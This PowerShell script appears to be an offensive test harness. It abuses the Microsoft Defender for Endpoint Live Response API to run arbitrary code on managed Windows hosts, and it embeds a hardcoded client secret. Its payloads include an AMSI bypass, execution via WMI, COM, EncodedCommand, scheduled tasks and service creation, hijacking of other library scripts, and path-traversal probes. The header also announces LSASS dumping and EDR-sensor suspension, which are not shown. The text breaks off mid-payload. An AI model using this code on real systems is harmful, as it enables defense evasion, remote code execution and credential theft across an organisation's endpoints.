$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# ============================================================
# ITER15E MEGA: CONSOLIDATED EXECUTION BYPASSES + STRESS TESTS
# - ALL delivery mechanisms (B64, Args, .py, .txt, random, multi-cmd)
# - ALL 15 execution methods via B64
# - Args stress tests (Unicode, backtick, multi-stmt, complex, pipes)
# - Direct-exec ALL methods via argsforbidden
# - Scriptless API edge cases (empty, nonexistent, path traversal)
# - Random library script hijacking + stress
# - Interactive shell (multi-round, bidirectional)
# - Injection chain (fresh inject + cross-session + APC queue)
# - SSN extraction + MsSense/SenseIR suspension
# - Credential chain (SAM/SYSTEM + LSASS MiniDump)
# - Cross-machine (ws4 + fs1)
# - AH audit (process, child, file, registry, alerts, injection)
# ============================================================
Write-Output "=== ITER15E MEGA EXECUTION BYPASSES ==="
Write-Output "START: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

$tenantId = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'

$script:tokenAcquiredAt = $null
$script:headers = $null

function Refresh-Token {
    $body = @{
        grant_type    = 'client_credentials'
        client_id     = $appId
        client_secret = $secret
        scope         = 'https://api.securitycenter.microsoft.com/.default'
    }
    $tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $body
    $script:headers = @{ Authorization = "Bearer $($tok.access_token)" }
    $script:tokenAcquiredAt = Get-Date
    Write-Output "TOKEN_REFRESH: $(Get-Date -Format 'HH:mm:ss')"
}
function Ensure-Token {
    if (-not $script:tokenAcquiredAt -or ((Get-Date) - $script:tokenAcquiredAt).TotalMinutes -gt 50) { Refresh-Token }
}
Refresh-Token

$ws2 = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
$ws4 = '0eb5275e814daed7bd60d139a48e9fed6bc61d56'
$fs1 = '9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a'
$machineNames = @{ $ws2 = 'ws2'; $ws4 = 'ws4'; $fs1 = 'fs1' }
$results = @{}

function Force-CleanSession($machineId) {
    Ensure-Token
    $machineName = $machineNames[$machineId]
    for ($i = 1; $i -le 3; $i++) {
        try {
            $allActs = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions?`$top=50" -Headers $script:headers -Method GET
            $active = $allActs.value | Where-Object { $_.machineId -eq $machineId -and $_.status -in @('InProgress','Pending') }
            if ($active.Count -eq 0) { Write-Output "  CleanSession($machineName): No active"; return }
            foreach ($a in $active) {
                try { Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$($a.id)/cancel" -Headers $script:headers -Method POST -Body '{"Comment":"i15e_clean"}' -ContentType 'application/json' | Out-Null } catch {}
            }
            Start-Sleep -Seconds 15
        } catch {}
    }
    Start-Sleep -Seconds 10
}

function Submit-LR-Raw($machineId, $commands, $comment) {
    Ensure-Token
    $body = @{ Commands = $commands; Comment = if ($comment) { $comment } else { "iter15e" } }
    $jsonBody = $body | ConvertTo-Json -Depth 5
    for ($attempt = 1; $attempt -le 5; $attempt++) {
        Ensure-Token
        try {
            $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$machineId/runliveresponse" `
                -Headers $script:headers -Method POST -Body $jsonBody -ContentType 'application/json'
            return @{ Success = $true; Response = $resp; Error = $null }
        } catch {
            $errBody = ""
            try { $stream = $_.Exception.Response.GetResponseStream(); $reader = New-Object System.IO.StreamReader($stream); $errBody = $reader.ReadToEnd() } catch {}
            if ($errBody -match 'ActiveRequestAlreadyExists') { Force-CleanSession $machineId; Start-Sleep -Seconds ([math]::Pow(2, $attempt) * 10) }
            elseif ($errBody -match '429') { Start-Sleep -Seconds ([math]::Pow(2, $attempt) * 15) }
            elseif ($errBody -match 'Unauthorized' -or $_.Exception.Message -match '401') { $script:tokenAcquiredAt = $null; Ensure-Token }
            else { return @{ Success = $false; Response = $null; Error = "$($_.Exception.Message) BODY=$errBody" } }
        }
    }
    return @{ Success = $false; Response = $null; Error = "MAX_RETRIES" }
}

function Submit-LR($machineId, $scriptName, $args_val, $comment, $timeoutSec) {
    Ensure-Token
    $cmd = @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = $scriptName }) }
    if ($args_val) { $cmd.params += @{ key = 'Args'; value = $args_val } }
    return Submit-LR-Raw -machineId $machineId -commands @($cmd) -comment $comment
}

function Wait-LRResult($actionId, $timeoutSec) {
    $deadline = (Get-Date).AddSeconds($timeoutSec)
    while ((Get-Date) -lt $deadline) {
        Ensure-Token
        try {
            $st = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId" -Headers $script:headers -Method GET
            if ($st.status -in @('Succeeded','Failed','Cancelled','TimeOut')) { return @{ status = $st.status; id = $actionId } }
        } catch { if ($_.Exception.Message -match '401') { $script:tokenAcquiredAt = $null; Ensure-Token } }
        Start-Sleep -Seconds 8
    }
    return @{ status = 'TIMEOUT'; id = $actionId }
}

function Get-LROutput($actionId) {
    Ensure-Token
    try {
        $dl = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineActions/$actionId/GetLiveResponseResultDownloadLink(index=0)" -Headers $script:headers -Method GET
        $raw = Invoke-RestMethod -Uri $dl.value -Method GET
        $out = if ($raw.PSObject.Properties['script_output']) { $raw.script_output } else { $raw | Out-String }
        return $out -replace '\x00',''
    } catch { return "GET_OUTPUT_FAIL: $($_.Exception.Message)" }
}

function Run-Test($testName, $machineId, $scriptName, $args_val, $timeoutSec) {
    Ensure-Token
    $wait = if ($timeoutSec) { $timeoutSec } else { 180 }
    Write-Output "[$testName] Starting on $($machineNames[$machineId])..."
    $sub = Submit-LR -machineId $machineId -scriptName $scriptName -args_val $args_val -comment "i15e_$testName" -timeoutSec $wait
    if (-not $sub.Success) { $results[$testName] = @{ Status = 'SUBMIT_FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $sub.Error }; Write-Output "[$testName] SUBMIT_FAIL: $($sub.Error)"; return }
    $actionId = $sub.Response.id
    Write-Output "[$testName] ActionId=$actionId -- waiting..."
    $final = Wait-LRResult -actionId $actionId -timeoutSec $wait
    $output = Get-LROutput -actionId $actionId
    $results[$testName] = @{ Status = $final.status; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }
    Write-Output "[$testName] $($final.status) at $(Get-Date -Format 'HH:mm:ss')"
}

function Run-Test-Raw($testName, $machineId, $commands, $comment, $timeoutSec) {
    Ensure-Token
    $wait = if ($timeoutSec) { $timeoutSec } else { 180 }
    Write-Output "[$testName] Starting on $($machineNames[$machineId])..."
    $sub = Submit-LR-Raw -machineId $machineId -commands $commands -comment $comment
    if (-not $sub.Success) { $results[$testName] = @{ Status = 'SUBMIT_FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $sub.Error }; Write-Output "[$testName] SUBMIT_FAIL: $($sub.Error)"; return }
    $actionId = $sub.Response.id
    Write-Output "[$testName] ActionId=$actionId -- waiting..."
    $final = Wait-LRResult -actionId $actionId -timeoutSec $wait
    $output = Get-LROutput -actionId $actionId
    $results[$testName] = @{ Status = $final.status; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }
    Write-Output "[$testName] $($final.status) at $(Get-Date -Format 'HH:mm:ss')"
}

function Run-AH($testName, $kql) {
    Ensure-Token
    Write-Output "[$testName] Running AH query..."
    try {
        $body = @{ Query = $kql } | ConvertTo-Json
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $script:headers -Method POST -Body $body -ContentType 'application/json'
        $rows = if ($resp.Results) { $resp.Results.Count } else { 0 }
        $output = "Rows=$rows`n"
        foreach ($row in ($resp.Results | Select-Object -First 20)) { $output += "  $($row | ConvertTo-Json -Compress)`n" }
        $results[$testName] = @{ Status = 'Succeeded'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }
        Write-Output "[$testName] Rows=$rows"
    } catch {
        if ($_.Exception.Message -match '401') { $script:tokenAcquiredAt = $null; Ensure-Token
            try { $body = @{ Query = $kql } | ConvertTo-Json; $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" -Headers $script:headers -Method POST -Body $body -ContentType 'application/json'
                $rows = if ($resp.Results) { $resp.Results.Count } else { 0 }; $output = "Rows=$rows`n"; foreach ($row in ($resp.Results | Select-Object -First 20)) { $output += "  $($row | ConvertTo-Json -Compress)`n" }
                $results[$testName] = @{ Status = 'Succeeded'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }; return
            } catch {} }
        $results[$testName] = @{ Status = 'FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $_.Exception.Message }
        Write-Output "[$testName] FAIL"
    }
}

function Encode-B64($code) { [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($code)) }

# ============================================================
# PHASE 0: CLEANUP ALL MACHINES
# ============================================================
Write-Output "`n=== PHASE 0: CLEANUP ==="
Force-CleanSession $ws2
Force-CleanSession $ws4
Force-CleanSession $fs1

# ============================================================
# PHASE 1: DELIVERY MECHANISM MATRIX (11 tests)
# Every way to deliver code: B64, Args, .py, .txt, random, dual-cmd, PutFile+Run
# ============================================================
Write-Output "`n=== PHASE 1: DELIVERY MECHANISM MATRIX ==="

# P1_A: B64 via st3_b64exec.ps1 — baseline
Run-Test -testName 'P1_A_B64_EXEC' -machineId $ws2 -scriptName 'st3_b64exec.ps1' `
    -args_val (Encode-B64 'Write-Output "B64_DELIVERY:$(whoami) PID=$PID HOST=$(hostname) TIME=$(Get-Date -f s)"')
Start-Sleep -Seconds 15

# P1_B: Args-only via st3_argsforbidden.ps1 — raw PS code in Args
Run-Test -testName 'P1_B_ARGS_DIRECT' -machineId $ws2 -scriptName 'st3_argsforbidden.ps1' `
    -args_val 'Write-Output "ARGS_DIRECT:$(whoami) PID=$PID HOST=$(hostname)"'
Start-Sleep -Seconds 15

# P1_C: .py extension as PowerShell
Run-Test -testName 'P1_C_PY_EXEC' -machineId $ws2 -scriptName 'test14.py' `
    -args_val (Encode-B64 'Write-Output "PY_EXEC:$(whoami) $(hostname) EXT=.py LANG=$($ExecutionContext.SessionState.LanguageMode)"')
Start-Sleep -Seconds 15

# P1_D: .txt extension as PowerShell
Run-Test -testName 'P1_D_TXT_EXEC' -machineId $ws2 -scriptName 'test14.txt' `
    -args_val 'TXT_HOST_$(hostname)'
Start-Sleep -Seconds 15

# P1_E: Random library script hijacking — use any tenant script
Ensure-Token
Write-Output "[P1_E] Listing library files..."
$randomScriptName = $null
try {
    $libFiles = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles" -Headers $script:headers -Method GET
    $psScripts = $libFiles.value | Where-Object { $_.fileName -match '\.ps1$' -and $_.fileName -ne 'st3_b64exec.ps1' -and $_.fileName -ne 'st3_argsforbidden.ps1' }
    $libCount = ($libFiles.value | Measure-Object).Count
    Write-Output "[P1_E] Library has $libCount files, $($psScripts.Count) .ps1 scripts"
    if ($psScripts.Count -gt 0) {
        # Pick first non-ours script
        $randomScriptName = $psScripts[0].fileName
        Write-Output "[P1_E] Using random script: $randomScriptName"
        Run-Test -testName 'P1_E_RANDOM_SCRIPT' -machineId $ws2 -scriptName $randomScriptName `
            -args_val 'Write-Output "HIJACKED:$(whoami) via random script"'
        Start-Sleep -Seconds 15
    } else {
        $results['P1_E_RANDOM_SCRIPT'] = @{ Status = 'SKIPPED'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = "No random .ps1 scripts found (only our 2)" }
        Write-Output "[P1_E] No random scripts, skipping"
    }
} catch {
    $results['P1_E_RANDOM_SCRIPT'] = @{ Status = 'FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $_.Exception.Message }
}

# P1_F: Dual RunScript in single API call
$cmd1 = @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = 'st3_argsforbidden.ps1' }, @{ key = 'Args'; value = 'Write-Output "DUAL_CMD1:$(hostname)"' }) }
$cmd2 = @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = 'st3_b64exec.ps1' }, @{ key = 'Args'; value = (Encode-B64 'Write-Output "DUAL_CMD2:$(whoami)"') }) }
Run-Test-Raw -testName 'P1_F_DUAL_CMD' -machineId $ws2 -commands @($cmd1, $cmd2) -comment 'i15e_dual'
Start-Sleep -Seconds 15

# P1_G: 5x RunScript in single API call (stress)
$cmds5 = @()
for ($i = 1; $i -le 5; $i++) {
    $cmds5 += @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = 'st3_argsforbidden.ps1' }, @{ key = 'Args'; value = "Write-Output `"MULTI5_CMD$i`:$(hostname)`"" }) }
}
Run-Test-Raw -testName 'P1_G_MULTI5_CMD' -machineId $ws2 -commands $cmds5 -comment 'i15e_multi5'
Start-Sleep -Seconds 15

# P1_H: PutFile + RunScript chain in single API call
$putCmd = @{ type = 'PutFile'; params = @(@{ key = 'FileName'; value = 'st3_b64exec.ps1' }) }
$runCmd = @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = 'st3_b64exec.ps1' }, @{ key = 'Args'; value = (Encode-B64 'Write-Output "PUT_THEN_RUN:$(hostname) PID=$PID"') }) }
Run-Test-Raw -testName 'P1_H_PUT_RUN' -machineId $ws2 -commands @($putCmd, $runCmd) -comment 'i15e_putrun'
Start-Sleep -Seconds 15

# P1_I: ws4 B64 delivery (Win11)
Run-Test -testName 'P1_I_WS4_B64' -machineId $ws4 -scriptName 'st3_b64exec.ps1' `
    -args_val (Encode-B64 'Write-Output "WS4_B64:$(whoami) $(hostname) OS=$((Get-WmiObject Win32_OperatingSystem).Caption)"')
Start-Sleep -Seconds 15

# P1_J: fs1 B64 delivery (Server2022)
Run-Test -testName 'P1_J_FS1_B64' -machineId $fs1 -scriptName 'st3_b64exec.ps1' `
    -args_val (Encode-B64 'Write-Output "FS1_B64:$(whoami) $(hostname) OS=$((Get-WmiObject Win32_OperatingSystem).Caption)"')
Start-Sleep -Seconds 15

# P1_K: B64 without Args (empty args — does script handle it?)
Run-Test -testName 'P1_K_B64_NO_ARGS' -machineId $ws2 -scriptName 'st3_b64exec.ps1'
Start-Sleep -Seconds 15

# ============================================================
# PHASE 2: ALL 15 EXECUTION METHODS VIA B64 (2 big payloads)
# ============================================================
Write-Output "`n=== PHASE 2: EXECUTION METHOD MATRIX ==="

# P2_A: Methods M1-M9, M11-M13 (direct + inline)
$p2a_code = @'
$ErrorActionPreference = 'Continue'
try { $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); $f=$a.GetField('amsiInitFailed','NonPublic,Static'); $f.SetValue($null,$true) } catch {}

Write-Output "=== EXEC_METHODS_PART1 ==="
$r = @()

# M1: Direct PS
$r += "M1_DIRECT=$(whoami)"

# M2: ScriptBlock::Create
$sb = [ScriptBlock]::Create('hostname'); $r += "M2_SB=$(& $sb)"

# M3: IEX
$r += "M3_IEX=$(IEX 'Get-Date -Format o')"

# M4: cmd.exe /c
$r += "M4_CMD=$(& cmd.exe /c 'echo CMD_OK_%COMPUTERNAME%')"

# M5: Nested PowerShell
$r += "M5_NESTED=$(& powershell.exe -NoP -C 'Write-Output NESTED_OK')"

# M6: .NET Process::Start
try {
    $psi = New-Object System.Diagnostics.ProcessStartInfo; $psi.FileName='cmd.exe'; $psi.Arguments='/c echo M6_DOTNET_OK'
    $psi.UseShellExecute=$false; $psi.RedirectStandardOutput=$true; $psi.CreateNoWindow=$true
    $p = [System.Diagnostics.Process]::Start($psi); $r += "M6_PROCESS=$($p.StandardOutput.ReadToEnd().Trim())"; $p.WaitForExit()
} catch { $r += "M6_PROCESS=ERR:$_" }

# M7: WMI Create
$tmpW = "C:\Temp\i15e_wmi.txt"; Remove-Item $tmpW -Force -ErrorAction SilentlyContinue
$wmi = ([wmiclass]"Win32_Process").Create("cmd /c echo WMI_OK > $tmpW"); Start-Sleep 2
$r += "M7_WMI=$(if (Test-Path $tmpW) { (Get-Content $tmpW).Trim() } else { 'NO_FILE' })"
Remove-Item $tmpW -Force -ErrorAction SilentlyContinue

# M8: Start-Process
$tmpS = "C:\Temp\i15e_sp.txt"; Remove-Item $tmpS -Force -ErrorAction SilentlyContinue
Start-Process cmd.exe -ArgumentList "/c echo SP_OK > $tmpS" -Wait -NoNewWindow; Start-Sleep 1
$r += "M8_START=$(if (Test-Path $tmpS) { (Get-Content $tmpS).Trim() } else { 'NO_FILE' })"
Remove-Item $tmpS -Force -ErrorAction SilentlyContinue

# M9: EncodedCommand
$ecB = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('Write-Output "EC_OK"'))
$r += "M9_EC=$(& powershell.exe -NoP -EncodedCommand $ecB)"

# M11: File write + dot-source
$tmp11 = "$env:TEMP\i15e_m11.ps1"; 'Write-Output "M11_FILE_OK"' | Set-Content $tmp11
$r += "M11_FILE=$(. $tmp11)"; Remove-Item $tmp11 -Force -ErrorAction SilentlyContinue

# M12: Dot-source inline
$r += "M12_DOT=$(. ([ScriptBlock]::Create('Write-Output "DOT_INLINE_OK"')))"

# M13: WScript.Shell COM
try {
    $ws = New-Object -COM WScript.Shell; $ex = $ws.Exec('cmd /c echo M13_COM_OK')
    do { Start-Sleep -ms 100 } while ($ex.Status -eq 0)
    $r += "M13_WSCRIPT=$($ex.StdOut.ReadAll().Trim())"
} catch { $r += "M13_WSCRIPT=ERR:$_" }

foreach ($x in $r) { Write-Output $x }
Write-Output "METHODS_PART1_COUNT=$($r.Count)"
'@
Run-Test -testName 'P2_A_METHODS_PART1' -machineId $ws2 -scriptName 'st3_b64exec.ps1' -args_val (Encode-B64 $p2a_code) -timeoutSec 240
Start-Sleep -Seconds 15

# P2_B: Methods M10, M14, M15 (Reflection, SchTask, Service)
$p2b_code = @'
$ErrorActionPreference = 'Continue'
try { $a=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils'); $f=$a.GetField('amsiInitFailed','NonPublic,Static'); $f.SetValue($null,$true) } catch {}

Write-Output "=== EXEC_METHODS_PART2 ==="
$r = @()

# M10: Reflection Assembly
try {
    $code = @"
using System;
public class I15EReflect {
    public static string Run() { return "M10_REFLECT_PID=" + System.Diagnostics.Process.GetCurrentProcess().Id; }
}
"@
    Add-Type -TypeDefinition $code -Language CSharp
    $r += "M10_REFLECT=$([I15EReflect]::Run())"
} catch { $r += "M10_REFLECT=ERR:$_" }

# M14: Scheduled Task
$tmpT = "C:\Temp\i15e_st.txt"; Remove-Item $tmpT -Force -ErrorAction SilentlyContinue
& schtasks /create /tn "i15e_schtask" /tr "cmd /c echo SCHTASK_OK > $tmpT" /sc once /st 00:00 /f 2>&1 | Out-Null
& schtasks /run /tn "i15e_schtask" 2>&1 | Out-Null
Start-Sleep 3
$r += "M14_SCHTASK=$(if (Test-Path $tmpT) { (Get-Content $tmpT).Trim() } else { 'NO_FILE' })"
& schtasks /delete /tn "i15e_schtask" /f 2>&1 | Out-Null
Remove-Item $tmpT -Force -ErrorAction SilentlyContinue

# M15: Service creation
$tmpV = "C:\Temp\i15e_svc.txt"; Remove-Item $tmpV -Force -ErrorAction SilentlyContinue
& sc.exe create i15e_svc binPath= "cmd /c echo SVC_OK > $tmpV" type= own start= demand 2>&1 | Out-Null
& sc.exe start i15e_svc 2>&1 | Out-Null
Start-Sleep 3
$r += "M15_SERVICE=$(if (Test-Path $tmpV) { (Get-Content $tmpV).Trim() } else { 'NO_FILE' })"
& sc.exe delete i15e_svc 2>&1 | Out-Null
Remove-Item $tmpV -Force -ErrorAction SilentlyContinue

foreach ($x in $r) { Write-Output $x }
Write-Output "METHODS_PART2_COUNT=$($r.Count)"
'@
Run-Test -testName 'P2_B_METHODS_PART2' -machineId $ws2 -scriptName 'st3_b64exec.ps1' -args_val (Encode-B64 $p2b_code) -timeoutSec 240
Start-Sleep -Seconds 15

# ============================================================
# PHASE 3: ARGS STRESS TESTS (8 tests via argsforbidden)
# Test every edge case: Unicode, backtick, complex data, pipes, nested
# ============================================================
Write-Output "`n=== PHASE 3: ARGS STRESS TESTS ==="

# P3_A: Multi-statement with semicolons
Run-Test -testName 'P3_A_MULTI_STMT' -machineId $ws2 -scriptName 'st3_argsforbidden.ps1' `
    -args_val '$a=1; $b=2; $c=$a+$b; Write-Output "MULTI:SUM=$c PID=$PID HOST=$(hostname) USER=$(whoami)"'
Start-Sleep -Seconds 15

# P3_B: Pipeline with aliases
Run-Test -testName 'P3_B_PIPELINE' -machineId $ws2 -scriptName 'st3_argsforbidden.ps1' `
    -args_val 'Get-Process | Select-Object -First 5 | Format-Table Name,Id,WS -AutoSize | Out-String'
Start-Sleep -Seconds 15

# P3_C: ScriptBlock::Create in Args (nested execution)
Run-Test -testName 'P3_C_SB_IN_ARGS' -machineId $ws2 -scriptName 'st3_argsforbidden.ps1' `
    -args_val '$sb=[ScriptBlock]::Create(''whoami /priv''); $r=& $sb; Write-Output "SB_ARGS:$($r | Select-Object -First 3 | Out-String)"'
Start-Sleep -Seconds 15

# P3_D: IEX in Args
Run-Test -testName 'P3_D_IEX_ARGS' -machineId $ws2 -scriptName 'st3_argsforbidden.ps1' `
    -args_val 'IEX ''Write-Output "IEX_IN_ARGS:$(Get-Date -f s) HOST=$(hostname)"'''
Start-Sleep -Seconds 15

# P3_E: Hashtable + complex data structures
Run-Test -testName 'P3_E_COMPLEX_DATA' -machineId $ws2 -scriptName 'st3_argsforbidden.ps1' `
    -args_val '$h=@{}; $h[''key1'']=''val1''; $h[''pid'']=$PID; Write-Output "HASH: key1=$($h.key1) pid=$($h.pid)"'
Start-Sleep -Seconds 15

# P3_F: Backtick escape characters
Run-Test -testName 'P3_F_BACKTICK' -machineId $ws2 -scriptName 'st3_argsforbidden.ps1' `
    -args_val 'Write-Output "LINE1`nLINE2`tTABBED`nLINE3"'
Start-Sleep -Seconds 15

# P3_G: Special variables ($_, $?, $LASTEXITCODE)
Run-Test -testName 'P3_G_SPECIAL_VARS' -machineId $ws2 -scriptName 'st3_argsforbidden.ps1' `
    -args_val '$null -eq $null; Write-Output "QMARK=$? PID=$PID LASTEX=$LASTEXITCODE VER=$($PSVersionTable.PSVersion)"'
Start-Sleep -Seconds 15

# P3_H: ForEach alias (% instead of blocked ForEach)
Run-Test -testName 'P3_H_FOREACH_ALIAS' -machineId $ws2 -scriptName 'st3_argsforbidden.ps1' `
    -args_val '''a'',''b'',''c'' | % { Write-Output "ITEM:$_" }'
Start-Sleep -Seconds 15

# ============================================================
# PHASE 3B: DIRECT-EXEC ALL METHODS VIA ARGSFORBIDDEN (8 tests)
# Same execution methods but delivered through Args injection
# ============================================================
Write-Output "`n=== PHASE 3B: DIRECT-EXEC VIA ARGS ==="

# P3B_A: cmd.exe /c via Args
Run-Test -testName 'P3B_A_CMD_VIA_ARGS' -machineId $ws2 -scriptName 'st3_argsforbidden.ps1' `
    -args_val '$r = cmd.exe /c "echo CMD_VIA_ARGS_%COMPUTERNAME%"; Write-Output "CMD_ARGS:$r"'
Start-Sleep -Seconds 15

# P3B_B: Nested PS via Args
Run-Test -testName 'P3B_B_NESTED_VIA_ARGS' -machineId $ws2 -scriptName 'st3_argsforbidden.ps1' `
    -args_val '$r = powershell.exe -NoP -C ''Write-Output NESTED_VIA_ARGS''; Write-Output "NESTED:$r"'
Start-Sleep -Seconds 15

# P3B_C: .NET method via Args
Run-Test -testName 'P3B_C_DOTNET_VIA_ARGS' -machineId $ws2 -scriptName 'st3_argsforbidden.ps1' `
    -args_val 'Write-Output "NET_HOSTNAME=$([System.Net.Dns]::GetHostName()) NET_USER=$([System.Environment]::UserName)"'
Start-Sleep -Seconds 15

# P3B_D: WMI via Args
Run-Test -testName 'P3B_D_WMI_VIA_ARGS' -machineId $ws2 -scriptName 'st3_argsforbidden.ps1' `
    -args_val '$os = Get-WmiObject Win32_OperatingSystem; Write-Output "WMI:$($os.Caption) BUILD=$($os.BuildNumber)"'
Start-Sleep -Seconds 15

# P3B_E: File write/read via Args
Run-Test -testName 'P3B_E_FILE_VIA_ARGS' -machineId $ws2 -scriptName 'st3_argsforbidden.ps1' `
    -args_val '"ARGS_FILE_WRITE" | Set-Content C:\Temp\i15e_args.txt; $c = Get-Content C:\Temp\i15e_args.txt; Remove-Item C:\Temp\i15e_args.txt -Force; Write-Output "FILE:$c"'
Start-Sleep -Seconds 15

# P3B_F: Registry via Args
Run-Test -testName 'P3B_F_REG_VIA_ARGS' -machineId $ws2 -scriptName 'st3_argsforbidden.ps1' `
    -args_val 'New-Item -Path HKLM:\SOFTWARE\I15E -Force | Out-Null; Set-ItemProperty HKLM:\SOFTWARE\I15E -Name test -Value "ARGS_REG"; $v = (Get-ItemProperty HKLM:\SOFTWARE\I15E).test; Remove-Item HKLM:\SOFTWARE\I15E -Force; Write-Output "REG:$v"'
Start-Sleep -Seconds 15

# P3B_G: Environment variable via Args
Run-Test -testName 'P3B_G_ENV_VIA_ARGS' -machineId $ws2 -scriptName 'st3_argsforbidden.ps1' `
    -args_val '[Environment]::SetEnvironmentVariable(''I15E_TEST'',''ARGS_ENV'',''Machine''); $v=[Environment]::GetEnvironmentVariable(''I15E_TEST'',''Machine''); [Environment]::SetEnvironmentVariable(''I15E_TEST'',$null,''Machine''); Write-Output "ENV:$v"'
Start-Sleep -Seconds 15

# P3B_H: EncodedCommand via Args (double encoding!)
Run-Test -testName 'P3B_H_EC_VIA_ARGS' -machineId $ws2 -scriptName 'st3_argsforbidden.ps1' `
    -args_val '$ecB64=[Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes(''Write-Output "EC_VIA_ARGS_OK"'')); $r = powershell.exe -NoP -EncodedCommand $ecB64; Write-Output "EC_ARGS:$r"'
Start-Sleep -Seconds 15

# ============================================================
# PHASE 3C: SCRIPTLESS API EDGE CASES (4 tests)
# What happens with empty, nonexistent, wrong type scripts?
# ============================================================
Write-Output "`n=== PHASE 3C: SCRIPTLESS API TESTS ==="

# P3C_A: Nonexistent script name
$nonexCmd = @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = 'DOESNOTEXIST_i15e.ps1' }, @{ key = 'Args'; value = 'whoami' }) }
Run-Test-Raw -testName 'P3C_A_NONEXIST' -machineId $ws2 -commands @($nonexCmd) -comment 'i15e_nonexist'
Start-Sleep -Seconds 15

# P3C_B: Empty script name
$emptyCmd = @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = '' }, @{ key = 'Args'; value = 'whoami' }) }
Run-Test-Raw -testName 'P3C_B_EMPTY_NAME' -machineId $ws2 -commands @($emptyCmd) -comment 'i15e_empty'
Start-Sleep -Seconds 15

# P3C_C: Script with path traversal in name
$traverseCmd = @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = '..\..\..\..\windows\system32\calc.exe' }, @{ key = 'Args'; value = 'test' }) }
Run-Test-Raw -testName 'P3C_C_TRAVERSAL' -machineId $ws2 -commands @($traverseCmd) -comment 'i15e_traverse'
Start-Sleep -Seconds 15

# P3C_D: RunScript with only Args, no ScriptName key
$noScriptCmd = @{ type = 'RunScript'; params = @(@{ key = 'Args'; value = 'Write-Output "NO_SCRIPT_NAME"' }) }
Run-Test-Raw -testName 'P3C_D_NO_SCRIPTNAME' -machineId $ws2 -commands @($noScriptCmd) -comment 'i15e_noscript'
Start-Sleep -Seconds 15

# ============================================================
# PHASE 3D: RANDOM LIBRARY SCRIPT STRESS (3 tests)
# ============================================================
Write-Output "`n=== PHASE 3D: RANDOM LIBRARY STRESS ==="

Ensure-Token
try {
    $libFiles = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/libraryfiles" -Headers $script:headers -Method GET
    $allScripts = $libFiles.value | Where-Object { $_.fileName -match '\.(ps1|py|txt)$' }
    $libInfo = "TOTAL_FILES=$($libFiles.value.Count) SCRIPTS=$($allScripts.Count)`n"
    foreach ($sf in ($allScripts | Select-Object -First 20)) {
        $libInfo += "  $($sf.fileName) TYPE=$($sf.fileType) CREATED=$($sf.creationTime)`n"
    }
    $results['P3D_LIBRARY_ENUM'] = @{ Status = 'Succeeded'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $libInfo }
    Write-Output "[P3D_LIBRARY_ENUM] Found $($allScripts.Count) scripts"

    # Try executing up to 3 different random scripts with Args
    $tried = 0
    foreach ($sf in $allScripts) {
        if ($sf.fileName -in @('st3_b64exec.ps1','st3_argsforbidden.ps1','test14.py','test14.txt')) { continue }
        $tried++
        if ($tried -gt 3) { break }
        Write-Output "[P3D_RAND$tried] Trying: $($sf.fileName)"
        Run-Test -testName "P3D_RAND$tried`_$($sf.fileName -replace '[^a-zA-Z0-9]','_')" -machineId $ws2 -scriptName $sf.fileName `
            -args_val 'Write-Output "RANDOM_EXEC:$(whoami) SCRIPT=$($MyInvocation.ScriptName) ARGS=$args"' -timeoutSec 120
        Start-Sleep -Seconds 15
    }
    if ($tried -eq 0) {
        $results['P3D_RAND_SKIP'] = @{ Status = 'SKIPPED'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = 'No additional scripts to hijack' }
    }
} catch {
    $results['P3D_LIBRARY_ENUM'] = @{ Status = 'FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $_.Exception.Message }
}

# ============================================================
# PHASE 4: INTERACTIVE SHELL TESTS (3 tests)
# Multi-round: send cmd → get output → send next based on output
# ============================================================
Write-Output "`n=== PHASE 4: INTERACTIVE SHELL ==="

# P4_A: 3-command interactive loop via B64
$p4a_code = @'
Write-Output "=== INTERACTIVE_SHELL ==="

